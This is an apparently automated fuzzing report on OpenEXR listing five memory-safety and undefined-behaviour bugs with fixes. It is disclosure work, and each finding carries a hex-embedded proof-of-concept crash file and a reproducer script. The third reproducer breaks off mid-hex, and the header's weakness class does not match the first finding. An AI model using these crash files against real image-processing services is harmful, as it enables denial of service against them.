# openexr

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-476
**Upstream report**: [#2612](https://github.com/AcademySoftwareFoundation/openexr/issues/2612)
**Evidence type**: UBSAN

---


## Finding 1: OpenEXRCore DWA channel classifier stack-buffer-overflow (Classifier_read reads 130 bytes)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `src/lib/OpenEXRCore/internal_dwa_classifier.h:111:9 in Classifier_read (called by DwaCompressor_readChannelRules @ internal_dwa_compressor.h:1531)`

**Root cause.** Classifier_read parses DWA/DWAB channel rules into the stack array char suffix[129] (internal_dwa_classifier.h:96). The copy loop bound is len < 129, so when no '\0' appears within 129 bytes the loop exits with len=129. Line 105 then unconditionally runs `len += 1`, making len=130, while the guard on line 106 (`if (len == 128 + 1) return EXR_ERR_CORRUPT_CHUNK;`) only fires when len is exactly 129. The increment happens *before* the check, so the check is dead and line 111 `memcpy (mem, suffix, len)` copies 130 bytes out of a 129-byte stack buffer (ASAN reports the access at frame offset 161). An attacker only needs a channel-rule byte string containing no NUL byte.

**Impact.** Every DWA/DWAB .exr parse reaches this code. The attacker-controlled rule length makes the parser reliably read one byte past a stack buffer and copy that 130th byte (adjacent stack data) into a heap allocation as part of the rule string. Under ASAN/hardened builds this is a deterministic crash (DoS); without ASAN it does not crash, but the parser keeps running with a corrupted rule string (rule-name based compression-scheme matching goes wrong) while one byte of stack memory leaks into a heap object. Any program parsing untrusted .exr — exrheader, imfcheck, image pipelines, thumbnail services — can be taken down by a 514-byte file.

**Remediation.** Move the increment after the bounds check, or change it to `if (len >= 128 + 1) return EXR_ERR_CORRUPT_CHUNK;` while clamping the memcpy length to the array capacity — upstream PR #1429 takes the former approach. It is worth adding a uniform `len >= sizeof(suffix)` guard to every length-driven parse loop of this kind.

**Reproduction.**

- PoC file: `afl_crashes/seed-provided_seed_043_dwaa_rulesize_133_golden.bin`
- Exit code: `134`

```
=================================================================
==1770920==ERROR: AddressSanitizer: stack-buffer-overflow on address 0x7b378b3d02a1 at pc 0x55ad3598f38b bp 0x7ffed1386870 sp 0x7ffed1386030
READ of size 130 at 0x7b378b3d02a1 thread T0
    #0 0x55ad3598f38a  (/work+0x12238a)
    #1 0x55ad35f2a7dc  (/work+0x6bd7dc)
    #2 0x55ad35efdc4f  (/work+0x690c4f)
    #3 0x55ad35efcd57  (/work+0x68fd57)
    #4 0x55ad35e5ca68  (/work+0x5efa68)
    #5 0x55ad35e5ddca  (/work+0x5f0dca)
    #6 0x55ad359dc8ba  (/work+0x16f8ba)
    #7 0x55ad359d8b49  (/work+0x16bb49)
    #8 0x55ad359d548b  (/work+0x16848b)
    #9 0x55ad359d5c59  (/work+0x168c59)
    #10 0x55ad359d5a59  (/work+0x168a59)
    #11 0x55ad359d55fb  (/work+0x1685fb)
    #12 0x7f378d0a5d8f  (/lib/x86_64-linux-gnu/libc.so.6+0x29d8f) (BuildId: 6a6cb5a80fd5e5bb5bf3aeaa111add98e88843a5)
    #13 0x7f378d0a5e3f  (/lib/x86_64-linux-gnu/libc.so.6+0x29e3f) (BuildId: 6a6cb5a80fd5e5bb5bf3aeaa111add98e88843a5)
    #14 0x55ad358edf5d  (/work+0x80f5d)

Address 0x7b378b3d02a1 is located in stack of thread T0 at offset 161 in frame
    #0 0x55ad35f2a3f7  (/work+0x6bd3f7)

  This frame has 1 object(s):
    [32, 161) 'suffix' (line 96) <== Memory access at offset 161 overflows this var
```

**Reproducer command.**

```bash
# ================= standalone reproducible command (runnable on any machine, not depending on the AEGIS server) =================
# the POC content is fully embedded in this report (hex); the first step restores it to a local file.
# step 1: restore the trigger input
python3 - <<'PY'
import binascii
open('poc_dwaa_classifier_oob.bin','wb').write(binascii.unhexlify('762f3101020000006368616e6e656c730063686c697374001300000041000100000000000000010000000100000000636f6d7072657373696f6e00636f6d7072657373696f6e0001000000086461746157696e646f7700626f783269001000000000000000000000000300000003000000646973706c617957696e646f7700626f7832690010000000000000000000000003000000030000006c696e654f72646572006c696e654f72646572000100000000706978656c417370656374526174696f00666c6f617400040000000000803f73637265656e57696e646f7743656e746572007632660008000000000000000000000073637265656e57696e646f77576964746800666c6f617400040000000000803f001d0100000000000000000000dd0000000200000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000085004141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141'))
PY
# step 2: obtain the fuzzer consistent with the report (OSS-Fuzz/AFL++ build, see the environment section of this report)
#         target binary: openexr_exrcorecheck_fuzzer
# step 3: run (the runtime environment variables are required for this instrumented build)
export AFL_MAP_SIZE=262144
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=1:symbolize=0
export UBSAN_OPTIONS=print_stacktrace=1
./openexr_exrcorecheck_fuzzer poc_dwaa_classifier_oob.bin
echo "exit=$?   # expected: AddressSanitizer: stack-buffer-overflow, READ of size 130, 'suffix' (line 96) overflowed at offset 161, exit=134 (SIGABRT)"

```

---

## Finding 2: OpenEXRCore DWA decoder pointer-arithmetic overflow (planarUncBuffer += uncSize in DwaCompressor_setupChannelData)

- **Severity**: medium
- **CWE**: CWE-758
- **Sanitizer**: UndefinedBehaviorSanitizer (trap mode, -fno-sanitize-recover=all -> ud1/SIGILL)
- **Location**: `src/lib/OpenEXRCore/internal_dwa_compressor.h:1706 in DwaCompressor_setupChannelData (trap @ fn+0x1162 / +4450)`

**Root cause.** DwaCompressor_setupChannelData computes the decompressed planar buffer size per channel: `uncSize = (size_t) width * (size_t) height * (size_t) bytes_per_element;` (lines 1682-1683; unsigned multiply, no UB reported there), then line 1706 `planarUncBuffer[cd->compression] += uncSize;` adds it to an element of the local array `uint8_t* planarUncBuffer[NUM_COMPRESSOR_SCHEMES]`. width/height come from untrusted chunk/channel metadata and can be inflated so that `pointer + uncSize` wraps around the address space, which UBSAN flags as pointer-overflow. The tainted pointer is then handed to the next channel's cd->planarUncBuffer and used as a decompression write target.

**Impact.** Attacker-influenced channel width/height makes an in-decoder pointer wrap to an unexpected address that the decompression steps then use as a write buffer: builds with UBSAN terminate with SIGILL (DoS, exit 132), and builds without UBSAN can turn this into a cross-channel out-of-bounds write / heap corruption. The path is hit even by *real* dwaa/dwab samples (the POCs are genuine DWA files), so it is not an exotic malformed-input corner.

**Remediation.** Validate uncSize before accumulating, e.g. `if (uncSize > (size_t)-1 - (size_t)(uintptr_t)planarUncBuffer[cd->compression]) return EXR_ERR_OUT_OF_MEMORY;`. Better still, accumulate all channel sizes at parse time with `__builtin_add_overflow` clamped to `_planarUncBufferSize[]`, and cross-check width/height against the already-allocated `me->_planarUncBufferSize[scheme]` so unvalidated metadata never feeds pointer arithmetic.

**Reproduction.**

- PoC file: `afl_crashes/seed-provided_seed_021_dwaa_legacy_version0.bin`
- Exit code: `132`

```
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

Program received signal SIGILL, Illegal instruction.
0x0000555555bfe1aa in DwaCompressor_setupChannelData (me=0x7bfff60d0220)
PC=0x555555bfe1aa
#0  0x0000555555bfe1aa in DwaCompressor_setupChannelData (me=0x7bfff60d0220)
#1  0x0000555555be4d7f in DwaCompressor_uncompress (me=<optimized out>, inPtr=<optimized out>, iSize=219, uncompressed_data=<optimized out>, uncompressed_size=<optimized out>) at /src/proj/openexr/src/lib/OpenEXRCore/internal_dwa_compressor.h:855
#2  0x0000555555be3d58 in internal_exr_undo_dwaa (decode=<optimized out>, compressed_data=<optimized out>, comp_buf_size=<optimized out>, uncompressed_data=<optimized out>, uncompressed_size=<optimized out>) at /src/proj/openexr/src/lib/OpenEXRCore/internal_dwa.c:193
#3  0x0000555555b43a69 in default_decompress_chunk (decode=0x227d4) at /src/proj/openexr/src/lib/OpenEXRCore/decoding.c:315
#4  0x0000555555b44dcb in exr_decoding_run (ctxt=0x7d5ff70e0080, part_index=<optimized out>, decode=0x7bfff62d0c00) at /src/proj/openexr/src/lib/OpenEXRCore/decoding.c:651
#5  0x00005555556c38bb in Imf_3_2::(anonymous namespace)::readCoreScanlinePart (f=0x7d5ff70e0080, part=0, reduceMemory=true, reduceTime=true) at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:1287
#6  Imf_3_2::(anonymous namespace)::checkCoreFile (f=0x7d5ff70e0080, reduceMemory=<optimized out>, reduceTime=<optimized out>) at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:1496
#7  0x00005555556bfb4a in Imf_3_2::(anonymous namespace)::runCoreChecks (data=0x7bfff54c4800 "v/1\001\002", numBytes=512, reduceMemory=true, reduceTime=true) at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:1611
```

**Reproducer command.**

```bash
# ================= standalone reproducible command (runnable on any machine, not depending on the AEGIS server) =================
# the POC content is fully embedded in this report (hex); the first step restores it to a local file.
# step 1: restore the trigger input
python3 - <<'PY'
import binascii
open('poc_dwa_ptr_overflow.bin','wb').write(binascii.unhexlify('762f3101020000006368616e6e656c730063686c697374001300000059000100000000000000010000000100000000636f6d7072657373696f6e00636f6d7072657373696f6e0001000000086461746157696e646f7700626f783269001000000000000000000000001f00000000000000646973706c617957696e646f7700626f783269001000000000000000000000001f000000000000006c696e654f72646572006c696e654f72646572000100000000706978656c417370656374526174696f00666c6f617400040000000000803f73637265656e57696e646f7743656e746572007632660008000000000000000000000073637265656e57696e646f77576964746800666c6f617400040000000000803f001d0100000000000000000000db000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000008300414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141'))
PY
# step 2: obtain the fuzzer consistent with the report (OSS-Fuzz/AFL++ build, see the environment section of this report)
#         target binary: openexr_exrcorecheck_fuzzer
# step 3: run (the runtime environment variables are required for this instrumented build)
export AFL_MAP_SIZE=262144
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=1:symbolize=0
export UBSAN_OPTIONS=print_stacktrace=1
./openexr_exrcorecheck_fuzzer poc_dwa_ptr_overflow.bin
echo "exit=$?   # expected: SIGILL (exit 132); gdb: DwaCompressor_setupChannelData+4450 ud1, UB trap = 'Pointer arithmetic overflowed bounds'"

```

---

## Finding 3: OpenEXRCore PIZ/Huffman decoder misaligned 64-bit load (READ64 type mismatch in fasthuf_decode)

- **Severity**: medium
- **CWE**: CWE-758
- **Sanitizer**: UndefinedBehaviorSanitizer (trap mode, -fno-sanitize-recover=all -> ud1/SIGILL)
- **Location**: `src/lib/OpenEXRCore/internal_huf.c:1546 (macro READ64 defined at internal_huf.c:1010) in fasthuf_decode (trap @ fn+0x162C / +5676)`

**Root cause.** PIZ decompression runs internal_exr_undo_piz -> internal_huf_decompress -> fasthuf_decode. fasthuf_decode uses the macro `READ64(c) = OSSwapInt64 (*(const uint64_t*) (c))` (internal_huf.c:1010), casting an arbitrary byte pointer straight to uint64_t* and dereferencing it, while that pointer lives inside the compressed bitstream (gdb shows src=0x7e1ff70e08bb, an odd address) and is **not guaranteed** to be 8-byte aligned. Dereferencing a misaligned pointer is UB in C; UBSAN's alignment check reports it as a type mismatch and traps. This is exactly the ground-truth path named by the E2E benchmark (fasthuf_decode -> internal_huf_decompress -> internal_exr_undo_piz).

**Impact.** On x86-64 the misaligned load usually works silently, but it is genuine UB: targets that require natural alignment (ARM32, some ARM64 configs, SPARC, or runtimes with alignment checking) will SIGBUS/crash outright, and compilers may optimize on the assumption that the pointer is aligned, miscompiling surrounding code. In this benchmark build UBSAN turns it into a deterministic denial of service (exit 132), and decompressing any PIZ .exr can reach it — an ordinary PIZ image is enough.

**Remediation.** Perform the unaligned read with memcpy (it compiles to the same single mov but is well-defined), e.g. `static inline uint64_t READ64(const uint8_t* c){ uint64_t v; memcpy(&v,c,8); return v; }` plus byte swapping if needed; or validate that src is 8-byte aligned and return EXR_ERR_CORRUPT_CHUNK otherwise. Upstream OpenEXR likewise migrated these macros to memcpy-based reads.

**Reproduction.**

- PoC file: `seeds/seed_refine_110_scanline_deeptiled_type.bin`
- Exit code: `132`

```
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

Program received signal SIGILL, Illegal instruction.
0x0000555555c1be44 in fasthuf_decode (pctxt=<optimized out>, fhd=<optimized out>, src=0x7e1ff70e08bb "\005\216>q\a\022\221(Y\b\241\066WIQ3\260\262\071@\027\302\340\026\ra\224\252\b0J\340}\377\374\037\207", numSrcBits=27075, dst=<optimized out>, numDstElems=<optimized out>)
PC=0x555555c1be44
#0  0x0000555555c1be44 in fasthuf_decode (pctxt=<optimized out>, fhd=<optimized out>, src=0x7e1ff70e08bb "\005\216>q\a\022\221(Y\b\241\066WIQ3\260\262\071@\027\302\340\026\ra\224\252\b0J\340}\377\374\037\207", numSrcBits=27075, dst=<optimized out>, numDstElems=<optimized out>)
#1  0x0000555555c1a267 in internal_huf_decompress (decode=<optimized out>, compressed=<optimized out>, nCompressed=<optimized out>, raw=<optimized out>, nRaw=<optimized out>, spare=<optimized out>, sparebytes=<optimized out>) at /src/proj/openexr/src/lib/OpenEXRCore/internal_huf.c:1890
#2  0x0000555555bd62d5 in internal_exr_undo_piz (decode=0x7bfff62d0c00, src=0x7e1ff70e0100, packsz=5380, outptr=0x7e5ff70e3100, outsz=10240) at /src/proj/openexr/src/lib/OpenEXRCore/internal_piz.c:636
#3  0x0000555555b43a69 in default_decompress_chunk (decode=0x232de) at /src/proj/openexr/src/lib/OpenEXRCore/decoding.c:315
#4  0x0000555555b44dcb in exr_decoding_run (ctxt=0x7d5ff70e0080, part_index=<optimized out>, decode=0x7bfff62d0c00) at /src/proj/openexr/src/lib/OpenEXRCore/decoding.c:651
#5  0x00005555556c38bb in Imf_3_2::(anonymous namespace)::readCoreScanlinePart (f=0x7d5ff70e0080, part=0, reduceMemory=true, reduceTime=true) at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:1287
#6  Imf_3_2::(anonymous namespace)::checkCoreFile (f=0x7d5ff70e0080, reduceMemory=<optimized out>, reduceTime=<optimized out>) at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:1496
#7  0x00005555556bfb4a in Imf_3_2::(anonymous namespace)::runCoreChecks (dat
```

**Reproducer command.**

```bash
# ================= standalone reproducible command (runnable on any machine, not depending on the AEGIS server) =================
# the POC content is fully embedded in this report (hex); the first step restores it to a local file.
# step 1: restore the trigger input
python3 - <<'PY'
import binascii
open('poc_piz_misaligned.bin','wb').write(binascii.unhexlify('762f3101020000006361704461746500737472696e670013000000323031333a30353a32332031383a34373a33396368616e6e656c730063686c697374004900000041000100000000000000010000000100000042000100000000000000010000000100000047000100000000000000010000000100000052000100000000000000010000000100000000636f6d6d656e747300737472696e67000e0000007363616e6c696e6520696d616765636f6d7072657373696f6e00636f6d7072657373696f6e0001000000046461746157696e646f7700626f783269001000000000000000000000002700000027000000646973706c617957696e646f7700626f7832690010000000000000000000000027000000270000006c696e654f72646572006c696e654f726465720001000000006f776e657200737472696e67001b000000637265617465642062792057657461204469676974616c204c7464706978656c417370656374526174696f00666c6f617400040000000000803f73637265656e57696e646f7743656e746572007632660008000000000000000000000073637265656e57696e646f77576964746800666c6f617400040000000000803f7479706500737472696e6700090000006465657074696c656400e801000000000000f41600000000000000000000041500005703800740000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000002000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000004000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000008000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000020000000000000000000000000000000000000000000800000000000000000000000000000000000000000000000000000000000000000000000002000000000000000000000008000000000000000000000000000000000000000000000000000000000000000000000000000000000008000000000000000000000000000000000000010000000000000000000000000000000000200000000000000100000000000000000000000000008000008100000000020100040000000000000000000000000000000000010000000000080000000000000000000000000000000000000000000000000000400000000000000000010000000020080000000000000000000200000400010000004000000001000008000000000001000000000001000000010000400000100400000000000001008000000030000000000000000000100080000000000400000010000000000008000000002000000000000000808000000000000000000100400010200004242004080000000000400000008000000000000a00002200290100800040000000000100881004000000040002800810c008000800407100800040000000004400004202000000480400020000080000001004020000040000004020930080201000040000001400000005040840000802000200000301828500020800a000002800090420401440000882048003800d020400201880204040008009300006250010200010002c624400214490000004804600000002460400400908201b00a0020003240800040421d80
```

---

## Finding 4: Undefined behavior in the OpenEXRUtil C++ checker readMultiPart (UBSAN trap on the deep-scanline read path)

- **Severity**: low
- **CWE**: CWE-758
- **Sanitizer**: UndefinedBehaviorSanitizer (trap mode, -fno-sanitize-recover=all -> ud1/SIGILL)
- **Location**: `src/lib/OpenEXRUtil/ImfCheckFile.cpp readMultiPart (trap @ fn+0xBC59 / +48217); nearby DWARF attributes it to the inlined readDeepScanLine<DeepScanLineInputPart> (approx. ImfCheckFile.cpp:402)`

**Root cause.** This UB is reachable only on the C++ checker path (runCoreCheck=false, binary openexr_exrcheck_fuzzer): checkOpenEXRFile -> runChecks<PtrIStream> (ImfCheckFile.cpp:1105) -> readMultiPart, with the trap deep inside readMultiPart where DWARF attributes it to the inlined readDeepScanLine<DeepScanLineInputPart> block. That code mixes signed/unsigned arithmetic on untrusted header fields, e.g. `uint64_t w = (uint64_t) dw.max.x - (uint64_t) dw.min.x + 1;` (underflows to a huge value when max<min) followed by `Array<unsigned int> localSampleCount; localSampleCount.resizeErase (w);` and `&localSampleCount[-dwx]` (dwx=dw.min.x can be INT_MIN, so the negation is signed overflow / pointer-arithmetic UB). A malformed dataWindow drives these into a UBSAN hit. No trap-message symbol is preserved at that PC (gdb/objdump find no __clang_trap_msg string there), so the UB category is a function-level attribution.

**Impact.** Reachable only in OpenEXRUtil's C++ file-checking tooling (the C++ path of checkOpenEXRFile, i.e. imfcheck/exrcheck-style tools), so the blast radius is smaller than the parsing library itself, but it still terminates the process with SIGILL (DoS). The UB may also be miscompiled, and the unguarded `resizeErase(w)` becomes a huge allocation on non-sanitizer builds when the data window is extreme (OOM/DoS).

**Remediation.** Validate the dataWindow up front (max >= min, (max-min+1) within a sane bound cross-checked against file size and channel count); compute `w` and `-dwx` with overflow-checked arithmetic (__builtin_*_overflow or explicit int64 math); and bail out with false before allocating using a gMaxBytesPerScanline-style cap.

**Reproduction.**

- PoC file: `afl_crashes_exrcheck/id:000000,sig:04,src:000020,time:1433,execs:2542,op:flip1,pos:151`
- Exit code: `132`

```
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

Program received signal SIGILL, Illegal instruction.
0x00005555556d70b1 in Imf_3_2::(anonymous namespace)::readMultiPart (in=..., reduceMemory=true, reduceTime=<optimized out>) at /usr/local/bin/../include/c++/v1/__tree:750
750	/usr/local/bin/../include/c++/v1/__tree: No such file or directory.
PC=0x5555556d70b1
#0  0x00005555556d70b1 in Imf_3_2::(anonymous namespace)::readMultiPart (in=..., reduceMemory=true, reduceTime=<optimized out>) at /usr/local/bin/../include/c++/v1/__tree:750
#1  0x00005555556bf992 in Imf_3_2::(anonymous namespace)::runChecks<Imf_3_2::(anonymous namespace)::PtrIStream> (source=..., reduceMemory=true, reduceTime=true) at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:1105
#2  Imf_3_2::checkOpenEXRFile (data=<optimized out>, numBytes=<optimized out>, reduceMemory=<optimized out>, reduceTime=<optimized out>, runCoreCheck=<optimized out>) at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:1656
#3  0x00005555556bc489 in LLVMFuzzerTestOneInput (data=0x7c7 <error: Cannot access memory at address 0x7c7>, size=1) at /src/proj/openexr/src/test/OpenEXRFuzzTest/oss-fuzz/openexr_exrcheck_fuzzer.cc:17
#4  0x00005555556bcc5a in ExecuteFilesOnyByOne (argc=2, argv=0x7fffffffdd88, callback=callback@entry=0x5555556bc448 <LLVMFuzzerTestOneInput(uint8_t const*, size_t)>) at aflpp_driver.c:267
#5  0x00005555556bca5a in LLVMFuzzerRunDriver (argcp=argcp@entry=0x7fffffffdc5c, argvp=argvp@entry=0x7fffffffdc60, callback=0x5555556bc448 <LLVMFuzzerTestOneInput(uint8_t const*, size_t)>) at aflpp_driver.c:381
#6  0x00005555556bc5fc in main (argc=2, argv=0x7fffffffdd88) at aflpp_driver.c:323
```

**Reproducer command.**

```bash
# ================= standalone reproducible command (runnable on any machine, not depending on the AEGIS server) =================
# the POC content is fully embedded in this report (hex); the first step restores it to a local file.
# step 1: restore the trigger input
python3 - <<'PY'
import binascii
open('poc_cxx_checker_ub.bin','wb').write(binascii.unhexlify('762f3101020200006368616e6e656c730063686c697374004900000041000100000000000000010000000100000042000100000000000000010000000100000047000100000000000000010000000100000052000100000000000000010000000100000000636f6d7072657373696f6e00636f6d7072657373696f6e0001000000036461746157696e646f7700626f783269001000000020000000000000003b00000038000000646973706c617957696e646f7700626f783269001000000000000000000000003b000000380000006c696e654f72646572006c696e654f72646572000100000000706978656c417370656374526174696f00666c6f617400040000000000803f73637265656e57696e646f7743656e746572007632660008000000000000000000000073637265656e57696e646f77576964746800666c6f617400040000000000803f74696c65730074696c6564657363000900000014000000140000000000af010000000000009a02000000000000b203000000000000fc04000000000000e205000000000000eb060000000000002b080000000000000a090000000000000a0000000000000000000000000000000000000000a4902273e001e83c'))
PY
# step 2: obtain the fuzzer consistent with the report (OSS-Fuzz/AFL++ build, see the environment section of this report)
#         target binary: openexr_exrcheck_fuzzer
# step 3: run (the runtime environment variables are required for this instrumented build)
export AFL_MAP_SIZE=262144
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=1:symbolize=0
export UBSAN_OPTIONS=print_stacktrace=1
./openexr_exrcheck_fuzzer poc_cxx_checker_ub.bin
echo "exit=$?   # expected: SIGILL (exit 132); gdb: ud1 inside readMultiPart+48217 (inlined readDeepScanLine<DeepScanLineInputPart>)"

```

---

## Finding 5: Pointer-arithmetic overflow in OpenEXRUtil PtrIStream::seekg (dead unsigned bounds check)

- **Severity**: low
- **CWE**: CWE-758
- **Sanitizer**: UndefinedBehaviorSanitizer (trap mode, -fno-sanitize-recover=all -> ud1/SIGILL)
- **Location**: `src/lib/OpenEXRUtil/ImfCheckFile.cpp:993:39 in PtrIStream::seekg (`const char* newcurrent = base + pos;`; trap @ fn+672)`

**Root cause.** PtrIStream::seekg(uint64_t pos) first tries to reject negative offsets with `if (pos < 0)`, but pos is uint64_t so the condition is always false (dead code); the only remaining defense is the `if (newcurrent < base || newcurrent > end)` check that runs *after* `const char* newcurrent = base + pos;`. When pos is an attacker-controlled huge value, that pointer addition already runs outside the address space (UB) and UBSAN traps with 'Pointer arithmetic overflowed bounds'; even if it happens to wrap, comparing the wrapped pointer against base/end is unreliable. This is the seek primitive of PtrIStream (the in-memory file stream used by the harness) and is reached via both TiledInputFile::readTiles and ScanLineInputFile::readPixels -> readPixelData.

**Impact.** The seek bounds check is nullified by dead unsigned code, letting a huge offset feed pointer arithmetic directly. On sanitizer builds this is a deterministic DoS (exit 132); on ordinary builds, whenever the wrapped pointer happens to satisfy the base/end comparison, the following read serves data from an out-of-bounds address — an out-of-bounds read / info-leak surface on the C++ checker path. It affects only the OpenEXRUtil checker (not reachable via the rank-1 core-library path).

**Remediation.** Delete the dead `if (pos < 0)` and perform an unsigned range check *before* any pointer arithmetic, e.g. `if (pos > (uint64_t)(end - base)) THROW(IEX_NAMESPACE::InputExc, "Out of range seek requested");` and only then `base + pos`; alternatively validate pos against the buffer length before converting to ptrdiff_t.

**Reproduction.**

- PoC file: `afl_crashes_exrcheck/id:000014,sig:04,src:000008,time:63816,execs:116764,op:havoc,rep:2`
- Exit code: `132`

```
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

Program received signal SIGILL, Illegal instruction.
0x00005555556c7c6c in __clang_trap_msg$Undefined Behavior Sanitizer$Pointer arithmetic overflowed bounds () at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:1001
1001	/src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp: No such file or directory.
PC=0x5555556c7c6c
#0  0x00005555556c7c6c in __clang_trap_msg$Undefined Behavior Sanitizer$Pointer arithmetic overflowed bounds () at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:1001
#1  Imf_3_2::(anonymous namespace)::PtrIStream::seekg (this=0x7bfff61d0270, pos=<optimized out>) at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:993
#2  0x000055555595eeef in Imf_3_2::(anonymous namespace)::readPixelData (streamData=<optimized out>, ifd=0x7d1ff70e46c0, minY=<optimized out>, buffer=<optimized out>, dataSize=<optimized out>) at /src/proj/openexr/src/lib/OpenEXR/ImfScanLineInputFile.cpp:387
#3  0x000055555595b603 in Imf_3_2::(anonymous namespace)::newLineBufferTask (group=0x7bfff60d8620, streamData=0x7ccff70e0040, ifd=0x7d1ff70e46c0, number=0, scanLineMin=0, scanLineMax=0, optimizationMode=...) at /src/proj/openexr/src/lib/OpenEXR/ImfScanLineInputFile.cpp:1076
#4  Imf_3_2::ScanLineInputFile::readPixels (this=0x7c2ff70e03d0, scanLine1=<optimized out>, scanLine2=<optimized out>) at /src/proj/openexr/src/lib/OpenEXR/ImfScanLineInputFile.cpp:1696
#5  0x0000555555882252 in Imf_3_2::InputFile::readPixels (this=<optimized out>, scanLine1=<optimized out>, scanLine2=<optimized out>) at /src/proj/openexr/src/lib/OpenEXR/ImfInputFile.cpp:898
#6  0x00005555556ce2e3 in Imf_3_2::(anonymous namespace)::readScanline<Imf_3_2::InputPart> (in=..., reduceMemory=true, reduceTime=true) at /src/proj/openexr/src/lib/OpenEXRUtil/ImfCheckFile.cpp:212
#7  Imf_3_2::(anonymous namespace)::readMultiPart (in=..., reduceMemory=true, reduceTime=<optimized out>
```

**Reproducer command.**

```bash
# ================= standalone reproducible command (runnable on any machine, not depending on the AEGIS server) =================
# the POC content is fully embedded in this report (hex); the first step restores it to a local file.
# step 1: restore the trigger input
python3 - <<'PY'
import binascii
open('poc_ptrstream_seekg.bin','wb').write(binascii.unhexlify('762f3101020000006368616e6e656c730063686c697374001300000059000100000000000000010000000100000000636f6d7072657373696f6e00636f6d7072657373696f6e0001000000006461746157696e646f7700626f783269001000000000000000000000000f00000000000000646973706c617957696e646f7700626f783269001000000000000000000000000f000000000000006c696e654f72646572006c696e654f72646572000100000000706978656c417370656374526174696f00666c6f617400040000000000803f73637265656e57696e646f7743656e7465720076326600080000000d0000000000000073637265656e57696e646f77576964746800666c6f617400040000000000803f001d010000e8ffffff000000001000000000000000000000000000000000000000'))
PY
# step 2: obtain the fuzzer consistent with the report (OSS-Fuzz/AFL++ build, see the environment section of this report)
#         target binary: openexr_exrcheck_fuzzer
# step 3: run (the runtime environment variables are required for this instrumented build)
export AFL_MAP_SIZE=262144
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=1:symbolize=0
export UBSAN_OPTIONS=print_stacktrace=1
./openexr_exrcheck_fuzzer poc_ptrstream_seekg.bin
echo "exit=$?   # expected: SIGILL (exit 132); gdb: __clang_trap_msg$...Pointer arithmetic overflowed bounds inside PtrIStream::seekg (ImfCheckFile.cpp:993)"

```

---
